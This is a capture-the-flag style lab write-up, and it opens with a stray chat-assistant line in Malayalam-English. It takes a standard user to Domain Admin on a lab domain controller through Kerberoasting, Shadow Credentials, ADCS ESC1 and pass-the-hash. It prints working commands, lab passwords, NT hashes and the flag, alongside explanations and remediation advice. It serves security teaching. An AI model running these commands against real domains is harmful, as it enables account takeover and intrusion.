# HACKSMART_LAB_2
Sheri, njan README file-il ninte details (name and Medium link) include cheythu, complete aayi update cheyyam. Ellam sections-um, file references-um, commands-um, concepts-um ellam undu.

---

# HackSmarter — Arasaka Lab Writeup (Assumed Breach to Domain Admin)

> **Author:** ADHITHYAN B
> **Medium:** [https://medium.com/@aadhibbabu2005](https://medium.com/@aadhibbabu2005)
> **Linkedin:** [https://www.linkedin.com/in/adhithyan-b-1003862aa/](https://www.linkedin.com/in/adhithyan-b-1003862aa/)
> **Lab:** Arasaka (HackSmarter Red Team)
> **Objective:** Escalate from a standard domain user (`faraday`) to Domain Administrator and retrieve the root flag.
> **Difficulty:** Intermediate
> **Target:** `10.1.216.113` — `DC01.hacksmarter.local`
> **Domain:** `hacksmarter.local`

---

## Table of Contents

1. [Lab Overview](#1-lab-overview)
2. [Environment Setup & Network Troubleshooting](#2-environment-setup--network-troubleshooting)
3. [Initial Enumeration](#3-initial-enumeration)
4. [BloodHound Collection & Analysis](#4-bloodhound-collection--analysis)
5. [Attack Step 1 — Kerberoasting `alt.svc`](#5-attack-step-1--kerberoasting-altsvc)
6. [Attack Step 2 — Shadow Credentials on `Yorinobu`](#6-attack-step-2--shadow-credentials-on-yorinobu)
7. [Attack Step 3 — Shadow Credentials on `Soulkiller.svc`](#7-attack-step-3--shadow-credentials-on-soulkillersvc)
8. [Attack Step 4 — ADCS Enumeration & ESC1](#8-attack-step-4--adcs-enumeration--esc1)
9. [Attack Step 5 — Domain Admin & Root Flag](#9-attack-step-5--domain-admin--root-flag)
10. [Full Attack Chain Summary](#10-full-attack-chain-summary)
11. [Credentials Collected](#11-credentials-collected)
12. [Key Concepts Explained](#12-key-concepts-explained)
13. [Lessons Learned & Remediation](#13-lessons-learned--remediation)
14. [Appendix — All Commands Used](#14-appendix--all-commands-used)
15. [Lab Files & Evidence](#15-lab-files--evidence)

---

## 1. Lab Overview

This lab simulates an **assumed breach** scenario. In a real-world penetration test, an "assumed breach" means the client gives you a valid low-privileged credential and asks: *"If an attacker already had this, how far could they get?"*

**Starting credentials:**

| Username | Password | Role |
|---|---|---|
| `faraday` | `hacksmarter123` | Standard domain user |

**Goal:** Escalate from `faraday` to **Domain Administrator** (`the_emperor`) and read the root flag from `C:\Users\Administrator\Desktop\root.txt`.

**Target machine details (from Nmap):**

| Port | Service | Notes |
|---|---|---|
| 53 | DNS | Domain name resolution |
| 88 | Kerberos | Authentication |
| 135 | MSRPC | Windows RPC |
| 139 | NetBIOS | Legacy SMB |
| 389 / 636 | LDAP / LDAPS | Directory services |
| 445 | SMB | File sharing (signing required) |
| 464 | kpasswd | Kerberos password change |
| 593 | RPC over HTTP | — |
| 3268 / 3269 | Global Catalog LDAP | — |
| 3389 | RDP | Remote Desktop |
| 5985 | WinRM | PowerShell remoting |

The host is **DC01**, a Windows Server 2022 Domain Controller for `hacksmarter.local`.

**Evidence file:** `nmap_initial.txt`

---

## 2. Environment Setup & Network Troubleshooting

### 2.1 The Problem

The first Nmap scan returned **all 1000 ports filtered**. Ping failed. The host appeared down.

### 2.2 Why This Happened

Two VPN interfaces were active at the same time:

```
tun0   UP   10.200.144.149/16
tun1   UP   10.200.144.202/16
```

The routing table sent all `10.1.0.0/16` traffic through `tun0`:

```
10.1.0.0/16 via 10.200.0.1 dev tun0 metric 200
```

But the Arasaka target was reachable **only through `tun1`**. Traffic was going out the wrong tunnel, so every probe was silently dropped.

### 2.3 Diagnosing the Routing Issue

```bash
# Show all interfaces and their IPs
ip -brief addr

# Check which interface the kernel uses to reach the target
ip route get 10.1.216.113

# Test reachability through a specific interface
ping -c 2 -I tun1 10.1.216.113
```

The ping through `tun1` succeeded (`ttl=126`), confirming the target was alive and reachable — just via the other tunnel.

### 2.4 The Fix

```bash
# Force all traffic to the target through tun1
sudo ip route add 10.1.216.113/32 dev tun1

# Verify
ip route get 10.1.216.113
# Output: 10.1.216.113 dev tun1 src 10.200.144.202
```

### 2.5 Hostname Resolution

Kerberos, LDAP, and SMB all rely on hostnames. Add the DC to `/etc/hosts`:

```bash
echo "10.1.216.113  DC01.hacksmarter.local  hacksmarter.local" | sudo tee -a /etc/hosts
ping -c 1 DC01.hacksmarter.local
```

**Why this matters:** Kerberos tickets are tied to the service principal name (SPN), which is a hostname. Without DNS/hosts resolution, authentication fails even when the IP is reachable.

---

## 3. Initial Enumeration

### 3.1 Nmap — Service Discovery

```bash
nmap -Pn -sC -sV -oN nmap_initial.txt 10.1.216.113
```

- `-Pn` — skip host discovery (target blocks ICMP)
- `-sC` — run default NSE scripts
- `-sV` — detect service versions
- `-oN` — save output to a file

**Key findings:**
- Domain: `hacksmarter.local`
- Host: `DC01.hacksmarter.local`
- SMB signing: **enabled and required** → SMB relay attacks are not possible
- OS: Windows Server 2022 Build 20348

**Evidence files:** `nmap_initial.txt`, `common_ports.txt`, `ack_scan.txt`

### 3.2 SMB Enumeration

```bash
smbclient -L //10.1.216.113 -U faraday%hacksmarter123 | tee smb_shares.txt
```

**Result:** `ADMIN$`, `C$`, `IPC$`, `NETLOGON`, `SYSVOL`. Faraday has READ on `IPC$`, `NETLOGON`, `SYSVOL` only.

```bash
nxc smb 10.1.216.113 -u faraday -p 'hacksmarter123' --shares --users | tee nxc_smb_enum.txt
```

**Result:** 15 domain users enumerated:

```
Administrator, Guest, krbtgt, Goro, alt.svc, Yorinobu, Hanako,
Faraday, Smasher, Soulkiller.svc, Hellman, kei.svc,
Silverhand.svc, Oda, the_emperor
```

Interesting descriptions:
- `alt.svc`, `kei.svc`, `Silverhand.svc` → *"Trapped for eternity"*
- `Soulkiller.svc` → *"Certificate managment for soulkiller AI"*
- `Goro` → *"Loyal to a fault"*
- `Hanako` → *"Waiting at embers"*

**Evidence files:** `smb_shares.txt`, `nxc_smb_enum.txt`, `alt_svc_nxc.txt`

### 3.3 LDAP Enumeration

```bash
nxc ldap 10.1.216.113 -u faraday -p 'hacksmarter123' --users --groups | tee nxc_ldap_enum.txt
```

**Key groups:**

| Group | Members | Why it matters |
|---|---|---|
| Domain Admins | 2 | Contains `Saburo Arasaka` (= `the_emperor`) and `Administrator` |
| Remote Desktop Users | 1 | `Yorinobu` |
| Remote Management Users | 1 | `Yorinobu` (WinRM access) |
| Certificate Service DCOM Access | 1 | Domain Users (group) |
| Enterprise Admins | 1 | — |

```bash
# Enumerate Domain Admins members
ldapsearch -x -H ldap://10.1.216.113 \
  -D 'faraday@hacksmarter.local' -w 'hacksmarter123' \
  -b 'DC=hacksmarter,DC=local' \
  '(&(objectClass=group)(cn=Domain Admins))' member | tee domain_admins.txt
```

**Output:**
```
member: CN=Saburo Arasaka,CN=Users,DC=hacksmarter,DC=local
member: CN=Administrator,CN=Users,DC=hacksmarter,DC=local
```

**Evidence files:** `nxc_ldap_enum.txt`, `domain_admins.txt`, `saburo_details.txt`, `all_users_ldap.txt`, `alt_svc_ldap.txt`, `alt_svc_details.txt`

### 3.4 AS-REP Roasting Check

```bash
nxc ldap 10.1.216.113 -u faraday -p 'hacksmarter123' --asreproast asrep.txt
```

**Result:** `No entries found!` — no users have Kerberos pre-authentication disabled. AS-REP roasting is not viable.

**Evidence file:** `asrep_output.txt`

### 3.5 Kerberoasting

```bash
nxc ldap 10.1.216.113 -u faraday -p 'hacksmarter123' \
  --kerberoasting kerberoast.txt | tee kerberoast_output.txt
```

**Result:** One service account returned an SPN ticket: **`alt.svc`** (SPN: `AI/blackwall.hacksmarter.local`).

**Why this works:** Service accounts with SPNs can be requested for a TGS (Ticket Granting Service) ticket by *any* authenticated domain user. The ticket is encrypted with the service account's password hash, which can be cracked offline.

**Evidence files:** `kerberoast.txt`, `kerberoast_output.txt`, `alt_svc_spn.txt`

---

## 4. BloodHound Collection & Analysis

### 4.1 Collection

```bash
bloodhound-python -u faraday -p 'hacksmarter123' \
  -d hacksmarter.local -ns 10.1.216.113 -c All \
  -o bh_output | tee bloodhound_run.txt
```

This produces JSON files (`bh_output_*_users.json`, `*_groups.json`, `*_computers.json`, etc.).

**Why BloodHound:** It maps all Active Directory objects and their ACLs (Access Control Lists) — showing *who can do what to whom*. This turns a blind enumeration into a visual attack path.

**Evidence files:** `bh_output_*.json` (users, groups, computers, domains, gpos, ous, containers), `bloodhound_run.txt`

### 4.2 Analyzing the JSON with `jq`

```bash
# Find who has permissions over Soulkiller.svc
cat bh_output_*_users.json bh_output_*_groups.json bh_output_*_computers.json \
  | jq '.data[] | select(.Aces != null) | select(.Aces[]?.PrincipalSID | test("S-1-5-21-...-1117")) | {name: .Properties.name, aces: .Aces}'
```

**Correction:** the SID `...-1117` belongs to **`Yorinobu`**, not `alt.svc`. This distinction is critical.

The real relationships discovered:

| Principal | Right | Target |
|---|---|---|
| `alt.svc` | GenericAll | `Yorinobu` |
| `Yorinobu` | GenericWrite | `Soulkiller.svc` |

**Lesson:** Always verify the SID maps to the correct account. `PrincipalSID` is the authoritative identifier, not the account name.

**Evidence files:** `bh_alt_svc_aces.txt`, `bh_alt_svc_outbound.txt`

### 4.3 Other Interesting ACLs

```bash
cat bh_output_*_users.json | jq '.data[] | select(.Properties.samaccountname=="alt.svc") | {name: .Properties.name, aces: .Aces}'
```

`alt.svc` has `AddKeyCredentialLink` inherited from Key Admins / Enterprise Key Admins — useful for Shadow Credentials attacks.

---

## 5. Attack Step 1 — Kerberoasting `alt.svc`

### 5.1 Crack the TGS Hash

```bash
hashcat -m 13100 kerberoast.txt ~/SecLists/Passwords/Leaked-Databases/rockyou.txt \
  | tee hashcat_kerberoast.txt
```

- `-m 13100` — Kerberos 5 TGS-REP etype 23 mode

**Result:** Password cracked in seconds → **`babygirl1`**

### 5.2 Verify the Credential

```bash
nxc smb 10.1.216.113 -u 'alt.svc' -p 'babygirl1' --shares
```

**Result:** `[+] hacksmarter.local\alt.svc:babygirl1` — valid.

### 5.3 Why This Works

Kerberoasting targets **service accounts with SPNs**. When a domain user requests a service ticket, the KDC encrypts it with the target service account's password hash. Since any authenticated user can request tickets, and the encryption is based on a weak password, the hash can be cracked offline without touching the target's authentication logs.

**Evidence files:** `kerberoast.txt`, `hashcat_kerberoast.txt`, `alt_svc_details.txt`

---

## 6. Attack Step 2 — Shadow Credentials on `Yorinobu`

### 6.1 Why Not Kerberoast Yorinobu?

`targetedKerberoast.py` successfully added an SPN to `Yorinobu` and extracted a TGS hash:

```bash
python3 targetedKerberoast.py -v -d hacksmarter.local \
  -u alt.svc -p babygirl1 --request-user yorinobu -o ~/HS@/yorinobu.txt
```

But Hashcat exhausted the entire rockyou wordlist without cracking it. **Yorinobu's password is strong.** So we need a method that does not depend on password strength.

### 6.2 Shadow Credentials Attack

**Concept:** Active Directory supports "key credentials" (`msDS-KeyCredentialLink`) for passwordless authentication (Windows Hello for Business). If an attacker can write to this attribute, they can add their own public key, then authenticate as the target user using the corresponding private key — **no password needed**.

`alt.svc` has `GenericAll` over `Yorinobu`, which includes write access to `msDS-KeyCredentialLink`.

```bash
certipy-ad shadow auto \
  -u alt.svc@hacksmarter.local -p babygirl1 \
  -account Yorinobu -dc-ip 10.1.216.113
```

**What Certipy does automatically:**
1. Generates a certificate + key pair
2. Adds the key credential to `Yorinobu`'s `msDS-KeyCredentialLink`
3. Authenticates as `Yorinobu` using the certificate
4. Requests a TGT
5. Retrieves the NT hash via PKINIT
6. Removes the key credential (cleanup)

**Result:** `Yorinobu` NT hash → **`5d21eb21b243284ed2cd8d04ac187c0f`**

### 6.3 Verify

```bash
nxc smb 10.1.216.113 -u Yorinobu -H 5d21eb21b243284ed2cd8d04ac187c0f
```

**Result:** `[+] hacksmarter.local\Yorinobu:5d21eb21...` — valid.

**Why Shadow Credentials is powerful:** It works regardless of password complexity. It only requires write access to `msDS-KeyCredentialLink`, which is often granted via GenericAll/GenericWrite on the user object.

**Evidence files:** `yorinobu.txt`, `yorinobu_verify.txt`, `hashcat_yorinobu.txt` (exhausted), `john_yorinobu.txt`

---

## 7. Attack Step 3 — Shadow Credentials on `Soulkiller.svc`

### 7.1 The ACL Path

BloodHound showed `Yorinobu` has **`GenericWrite`** over `Soulkiller.svc`. Same technique, next hop.

### 7.2 Execute

```bash
certipy-ad shadow auto \
  -u Yorinobu@hacksmarter.local -hashes 5d21eb21b243284ed2cd8d04ac187c0f \
  -account Soulkiller.svc -dc-ip 10.1.216.113
```

**Result:** `Soulkiller.svc` NT hash → **`f4ab68f27303bcb4024650d8fc5f973a`**

### 7.3 Why `Soulkiller.svc` Matters

Its description — *"Certificate managment for soulkiller AI"* — hints at **ADCS (Active Directory Certificate Services)**. In AD environments, a compromised account with enrollment rights over a vulnerable certificate template is often the shortest path to Domain Admin.

**Evidence files:** `certipy_soulkiller.txt`

---

## 8. Attack Step 4 — ADCS Enumeration & ESC1

### 8.1 Enumerate Certificate Templates

```bash
certipy-ad find \
  -u 'Soulkiller.svc@hacksmarter.local' \
  -hashes f4ab68f27303bcb4024650d8fc5f973a \
  -dc-ip 10.1.216.113 -vulnerable -stdout | tee ~/HS@/certipy_find.txt
```

**Findings:**
- CA: `hacksmarter-DC01-CA` on `DC01.hacksmarter.local`
- 34 templates total, 12 enabled
- **One vulnerable template: `AI_Takeover`**

### 8.2 Template `AI_Takeover` — ESC1 Analysis

| Property | Value | Significance |
|---|---|---|
| Enrollee Supplies Subject | **True** | Requester chooses the UPN/SID → can impersonate anyone |
| Client Authentication | **True** | Certificate can be used to authenticate |
| Requires Manager Approval | **False** | No approval needed |
| Authorized Signatures Required | 0 | No co-signer needed |
| Enrollment Rights | `Soulkiller.svc`, Domain Admins, Enterprise Admins | `Soulkiller.svc` can enroll |

**ESC1 definition:** A template where the enrollee can supply an arbitrary subject (UPN) and the certificate is usable for client authentication. This allows a low-privileged user with enrollment rights to obtain a certificate **as any domain user — including a Domain Admin**.

### 8.3 Request a Certificate as `the_emperor`

Recall from enumeration: `Saburo Arasaka` has `sAMAccountName = the_emperor` and is a member of **Domain Admins**. We impersonate him.

```bash
certipy-ad req \
  -u 'Soulkiller.svc@hacksmarter.local' \
  -hashes f4ab68f27303bcb4024650d8fc5f973a \
  -target 'hacksmarter.local' \
  -ca 'hacksmarter-DC01-CA' \
  -template 'AI_Takeover' \
  -upn 'the_emperor@hacksmarter.local' \
  -sid 'S-1-5-21-3154413470-3340737026-2748725799-1601'
```

**Why `-sid` is required:** After Microsoft's **KB5014754** patch, certificate-to-account binding is enforced. Including the target's SID in the certificate's security extension ensures the certificate maps to the correct account during PKINIT authentication.

**Result:** `the_emperor.pfx` saved.

### 8.4 Authenticate with the Certificate

```bash
certipy-ad auth -pfx the_emperor.pfx -dc-ip 10.1.216.113
```

**Result:**
```
Got hash for 'the_emperor@hacksmarter.local':
aad3b435b51404eeaad3b435b51404ee:d87640b0d83dc7f90f5f30bd6789b133
```

- `aad3b435b51404eeaad3b435b51404ee` = empty LM hash (standard for modern Windows)
- `d87640b0d83dc7f90f5f30bd6789b133` = **NT hash**

### 8.5 Verify Domain Admin Access

```bash
nxc smb 10.1.216.113 -u the_emperor -H d87640b0d83dc7f90f5f30bd6789b133
```

**Result:**
```
[+] hacksmarter.local\the_emperor:d87640b0d83dc7f90f5f30bd6789b133 (Pwn3d!)
```

`(Pwn3d!)` confirms administrative access.

**Evidence files:** `certipy_find.txt`, `the_emperor_verify.txt`

---

## 9. Attack Step 5 — Domain Admin & Root Flag

### 9.1 Remote Shell via Evil-WinRM

```bash
evil-winrm -i 10.1.216.113 -u the_emperor -H d87640b0d83dc7f90f5f30bd6789b133
```

**Why Evil-WinRM:** WinRM (port 5985) is enabled, and `the_emperor` is a Domain Admin. Evil-WinRM provides a PowerShell remoting shell using pass-the-hash authentication.

### 9.2 Read the Root Flag

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

**Root Flag:**
```
fcf1dd0f08d1068a2f151fd2ec5ecf05
```

### 9.3 Search for Flag Files (Confirmation)

```powershell
Get-ChildItem -Path C:\ -Filter "root*" -Recurse -ErrorAction SilentlyContinue
```

Confirms `root.txt` exists only at `C:\Users\Administrator\Desktop\root.txt` (32 bytes).

**Evidence files:** `evilwinrm_session.txt`

---

## 10. Full Attack Chain Summary

```
faraday (standard user)
   │
   │  Kerberoasting (SPN: AI/blackwall.hacksmarter.local)
   ▼
alt.svc (password: babygirl1)
   │
   │  GenericAll over Yorinobu → Shadow Credentials
   ▼
Yorinobu (NT hash: 5d21eb21...)
   │
   │  GenericWrite over Soulkiller.svc → Shadow Credentials
   ▼
Soulkiller.svc (NT hash: f4ab68f2...)
   │
   │  ADCS ESC1 on template AI_Takeover (Enrollee Supplies Subject)
   ▼
the_emperor / Saburo Arasaka (Domain Admin NT hash: d87640b0...)
   │
   │  Evil-WinRM (pass-the-hash)
   ▼
root.txt → fcf1dd0f08d1068a2f151fd2ec5ecf05
```

**Techniques used:**
1. **Kerberoasting** — offline cracking of service account TGS tickets
2. **Shadow Credentials** — abuse `msDS-KeyCredentialLink` via GenericAll/GenericWrite
3. **ADCS ESC1** — certificate template with enrollee-supplied subject
4. **Pass-the-Hash** — authenticate with NT hash via WinRM

---

## 11. Credentials Collected

| Account | Secret | Type | Source |
|---|---|---|---|
| `faraday` | `hacksmarter123` | Password | Starting credentials |
| `alt.svc` | `babygirl1` | Password | Kerberoasting |
| `Yorinobu` | `5d21eb21b243284ed2cd8d04ac187c0f` | NT hash | Shadow Credentials (from `alt.svc`) |
| `Soulkiller.svc` | `f4ab68f27303bcb4024650d8fc5f973a` | NT hash | Shadow Credentials (from `Yorinobu`) |
| `the_emperor` | `d87640b0d83dc7f90f5f30bd6789b133` | NT hash | ADCS ESC1 (as `Soulkiller.svc`) |

**Root flag:** `fcf1dd0f08d1068a2f151fd2ec5ecf05`

**Evidence file:** `all_credentials.txt`, `FINAL_REPORT.txt`

---

## 12. Key Concepts Explained

### 12.1 Assumed Breach
A penetration test model where the tester starts with valid low-privileged credentials, simulating an attacker who has already phished or stolen a user's login.

### 12.2 Kerberoasting
Any authenticated domain user can request a Kerberos TGS ticket for any service account that has an SPN. The ticket is encrypted with the service account's password hash. An attacker captures the ticket and cracks it offline — no interaction with the target needed.

**Defense:** Use long, random passwords (25+ chars) for service accounts, or use Group Managed Service Accounts (gMSA).

### 12.3 Shadow Credentials
Windows Hello for Business uses `msDS-KeyCredentialLink` to store public keys for passwordless auth. If an attacker can write to this attribute (via GenericAll, GenericWrite, or AddKeyCredentialLink), they can add their own key, authenticate as the target via PKINIT, and retrieve the NT hash — **without knowing the password**.

**Defense:** Restrict write access to `msDS-KeyCredentialLink`; audit ACLs on user objects.

### 12.4 ADCS ESC1
A misconfigured certificate template that allows the requester to specify an arbitrary Subject Alternative Name (UPN) and is usable for client authentication. Combined with enrollment rights, this lets an attacker request a certificate **as any user** and authenticate as them.

**Defense:** Remove `Enrollee Supplies Subject` from templates; require manager approval; restrict enrollment rights; enforce SID binding (KB5014754).

### 12.5 Pass-the-Hash
Windows authentication can use an NT hash directly (without the plaintext password) in NTLM authentication. Tools like Evil-WinRM and NetExec support `-H <hash>` to authenticate.

**Defense:** Enable Credential Guard; disable NTLM where possible; enforce Kerberos.

### 12.6 BloodHound
A tool that collects Active Directory data (users, groups, computers, GPOs, ACLs, sessions) and visualizes attack paths. It answers: *"Which sequence of permissions leads from my user to Domain Admin?"*

### 12.7 NetExec (`nxc`)
A Swiss-army knife for network enumeration and exploitation. Supports SMB, LDAP, WinRM, RDP, etc. Replaces CrackMapExec.

### 12.8 Certipy
A tool for enumerating and exploiting ADCS (Active Directory Certificate Services). Supports finding vulnerable templates (`find`), requesting certificates (`req`), authenticating with certificates (`auth`), and Shadow Credentials (`shadow`).

---

## 13. Lessons Learned & Remediation

| Weakness | Impact | Remediation |
|---|---|---|
| Weak service account password (`alt.svc` → `babygirl1`) | Kerberoastable → initial escalation | Use 25+ char random passwords or gMSA |
| Excessive ACL: `alt.svc` has GenericAll over `Yorinobu` | Shadow Credentials → account takeover | Apply least privilege; audit ACLs |
| Excessive ACL: `Yorinobu` has GenericWrite over `Soulkiller.svc` | Shadow Credentials → service account takeover | Remove unnecessary write permissions |
| ADCS ESC1 on `AI_Takeover` template | Any enrollee can impersonate Domain Admin | Remove `Enrollee Supplies Subject`; require approval; restrict enrollment |
| Service account with certificate enrollment rights | Direct path to Domain Admin via ESC1 | Restrict enrollment to privileged accounts only |
| Weak starting password (`faraday` → `hacksmarter123`) | Initial foothold | Enforce strong password policy |

---

## 14. Appendix — All Commands Used

### Network Setup
```bash
ip -brief addr
ip route get 10.1.216.113
ping -c 2 -I tun1 10.1.216.113
sudo ip route add 10.1.216.113/32 dev tun1
echo "10.1.216.113  DC01.hacksmarter.local  hacksmarter.local" | sudo tee -a /etc/hosts
```

### Enumeration
```bash
nmap -Pn -sC -sV -oN nmap_initial.txt 10.1.216.113
smbclient -L //10.1.216.113 -U faraday%hacksmarter123 | tee smb_shares.txt
nxc smb 10.1.216.113 -u faraday -p 'hacksmarter123' --shares --users | tee nxc_smb_enum.txt
nxc ldap 10.1.216.113 -u faraday -p 'hacksmarter123' --users --groups | tee nxc_ldap_enum.txt
ldapsearch -x -H ldap://10.1.216.113 -D 'faraday@hacksmarter.local' -w 'hacksmarter123' -b 'DC=hacksmarter,DC=local' '(&(objectClass=group)(cn=Domain Admins))' member | tee domain_admins.txt
ldapsearch -x -H ldap://10.1.216.113 -D 'faraday@hacksmarter.local' -w 'hacksmarter123' -b 'DC=hacksmarter,DC=local' '(cn=Saburo*)' | tee saburo_details.txt
ldapsearch -x -H ldap://10.1.216.113 -D 'faraday@hacksmarter.local' -w 'hacksmarter123' -b 'DC=hacksmarter,DC=local' '(objectClass=user)' sAMAccountName cn description memberOf | tee all_users_ldap.txt
nxc ldap 10.1.216.113 -u faraday -p 'hacksmarter123' --asreproast asrep.txt | tee asrep_output.txt
nxc ldap 10.1.216.113 -u faraday -p 'hacksmarter123' --kerberoasting kerberoast.txt | tee kerberoast_output.txt
```

### BloodHound
```bash
bloodhound-python -u faraday -p 'hacksmarter123' -d hacksmarter.local -ns 10.1.216.113 -c All -o bh_output | tee bloodhound_run.txt
cat bh_output_*_users.json | jq '.data[] | select(.Properties.samaccountname=="alt.svc") | {name: .Properties.name, aces: .Aces}'
cat bh_output_*_users.json bh_output_*_groups.json bh_output_*_computers.json | jq '.data[] | select(.Aces != null) | select(.Aces[]?.PrincipalSID | test("S-1-5-21-3154413470-3340737026-2748725799-1117")) | {name: .Properties.name, aces: .Aces}'
```

### Kerberoasting
```bash
hashcat -m 13100 kerberoast.txt ~/SecLists/Passwords/Leaked-Databases/rockyou.txt | tee hashcat_kerberoast.txt
nxc smb 10.1.216.113 -u 'alt.svc' -p 'babygirl1' --shares
```

### Targeted Kerberoasting (attempted on Yorinobu — uncracked)
```bash
git clone https://github.com/ShutdownRepo/targetedKerberoast.git
cd targetedKerberoast
python3 -m venv venv && source venv/bin/activate
pip install -r requirements.txt
python3 targetedKerberoast.py -v -d hacksmarter.local -u alt.svc -p babygirl1 --request-user yorinobu -o ~/HS@/yorinobu.txt
hashcat -m 13100 ~/HS@/yorinobu.txt ~/SecLists/Passwords/Leaked-Databases/rockyou.txt
```

### Shadow Credentials
```bash
certipy-ad shadow auto -u alt.svc@hacksmarter.local -p babygirl1 -account Yorinobu -dc-ip 10.1.216.113
nxc smb 10.1.216.113 -u Yorinobu -H 5d21eb21b243284ed2cd8d04ac187c0f
certipy-ad shadow auto -u Yorinobu@hacksmarter.local -hashes 5d21eb21b243284ed2cd8d04ac187c0f -account Soulkiller.svc -dc-ip 10.1.216.113
```

### ADCS ESC1
```bash
certipy-ad find -u 'Soulkiller.svc@hacksmarter.local' -hashes f4ab68f27303bcb4024650d8fc5f973a -dc-ip 10.1.216.113 -vulnerable -stdout | tee ~/HS@/certipy_find.txt
certipy-ad req -u 'Soulkiller.svc@hacksmarter.local' -hashes f4ab68f27303bcb4024650d8fc5f973a -target 'hacksmarter.local' -ca 'hacksmarter-DC01-CA' -template 'AI_Takeover' -upn 'the_emperor@hacksmarter.local' -sid 'S-1-5-21-3154413470-3340737026-2748725799-1601'
certipy-ad auth -pfx the_emperor.pfx -dc-ip 10.1.216.113
nxc smb 10.1.216.113 -u the_emperor -H d87640b0d83dc7f90f5f30bd6789b133
```

### Root Flag
```bash
evil-winrm -i 10.1.216.113 -u the_emperor -H d87640b0d83dc7f90f5f30bd6789b133
# Inside shell:
type C:\Users\Administrator\Desktop\root.txt
```

---

## 15. Lab Files & Evidence

All evidence files were saved in `~/HS@/`. Key files referenced in this report:

| File | Section | Purpose |
|---|---|---|
| `nmap_initial.txt` | 2, 3 | Full service/version scan |
| `common_ports.txt` | 2 | Common AD ports scan |
| `ack_scan.txt` | 2 | Firewall/routing diagnostics |
| `smb_shares.txt` | 3.2 | SMB share listing |
| `nxc_smb_enum.txt` | 3.2 | SMB shares + users enumeration |
| `nxc_ldap_enum.txt` | 3.3 | LDAP users + groups enumeration |
| `domain_admins.txt` | 3.3 | Domain Admins members |
| `saburo_details.txt` | 3.3 | Saburo Arasaka (= the_emperor) details |
| `all_users_ldap.txt` | 3.3 | All users, descriptions, memberships |
| `alt_svc_details.txt` | 3.5, 5 | `alt.svc` LDAP details + SPN |
| `alt_svc_spn.txt` | 3.5 | SPN confirmation |
| `asrep_output.txt` | 3.4 | AS-REP roasting check (negative) |
| `kerberoast.txt` / `kerberoast_output.txt` | 3.5, 5 | Kerberoast TGS hash for `alt.svc` |
| `hashcat_kerberoast.txt` | 5 | Cracked password `babygirl1` |
| `bh_output_*_*.json` | 4 | BloodHound raw data |
| `bloodhound_run.txt` | 4 | BloodHound collection log |
| `bh_alt_svc_aces.txt` | 4.3 | ACLs on `alt.svc` |
| `bh_alt_svc_outbound.txt` | 4.2 | `alt.svc` outbound permissions → `Yorinobu` |
| `yorinobu.txt` | 6.1 | Targeted Kerberoast hash for `Yorinobu` |
| `hashcat_yorinobu.txt` | 6.1 | Crack attempt (exhausted) |
| `yorinobu_verify.txt` | 6.3 | NT hash verification |
| `certipy_soulkiller.txt` | 7 | Shadow Credentials output for `Soulkiller.svc` |
| `certipy_find.txt` | 8 | ADCS enumeration — `AI_Takeover` ESC1 |
| `the_emperor_verify.txt` | 8.5, 9 | Domain Admin NT hash verification (Pwn3d!) |
| `evilwinrm_session.txt` | 9 | Evil-WinRM shell + root flag |
| `all_credentials.txt` | 11 | Consolidated credentials |
| `FINAL_REPORT.txt` | 11 | Root flag + attack chain summary |

**Intermediate/debug files** (not referenced above): `nmap_full.txt`, `bh_faraday_groups.txt`, `bh_saburo_details.txt`, `bh_soulkiller_aces.txt`, `nxc_targeted.txt`, `soulkiller_tgs.txt`, `hashcat_soulkiller.txt`, `john_yorinobu.txt`, `alt_svc_nxc.txt`, `alt_svc_ldap.txt`, `alt_svc_winrm.txt`, `alt_svc_rdp.txt`, `soulkiller_details.txt`, `soulkiller_spn.txt`, `soulkiller_sid.txt`, `targeted_kerberoast.txt`, `targeted_kerberoast_nxc.txt`, `sysvol_list.txt`, `netlogon_list.txt`, `secretsdump.txt`.

---

## Disclaimer

This writeup documents a **legal, authorized penetration test** conducted inside the HackSmarter lab environment. All techniques shown are for **educational purposes only**. Never test systems without explicit written authorization.

---

**Author:** ADHITHYAN B
**Medium:** [https://medium.com/@aadhibbabu2005](https://medium.com/@aadhibbabu2005)
**Linkedin:** [https://www.linkedin.com/in/adhithyan-b-1003862aa/](https://www.linkedin.com/in/adhithyan-b-1003862aa/)

**Lab completed:** ✅
**Root flag:** `fcf1dd0f08d1068a2f151fd2ec5ecf05`
**Path:** `faraday` → Kerberoast → `alt.svc` → Shadow Credentials → `Yorinobu` → Shadow Credentials → `Soulkiller.svc` → ADCS ESC1 → `the_emperor` (Domain Admin) → Evil-WinRM → root flag
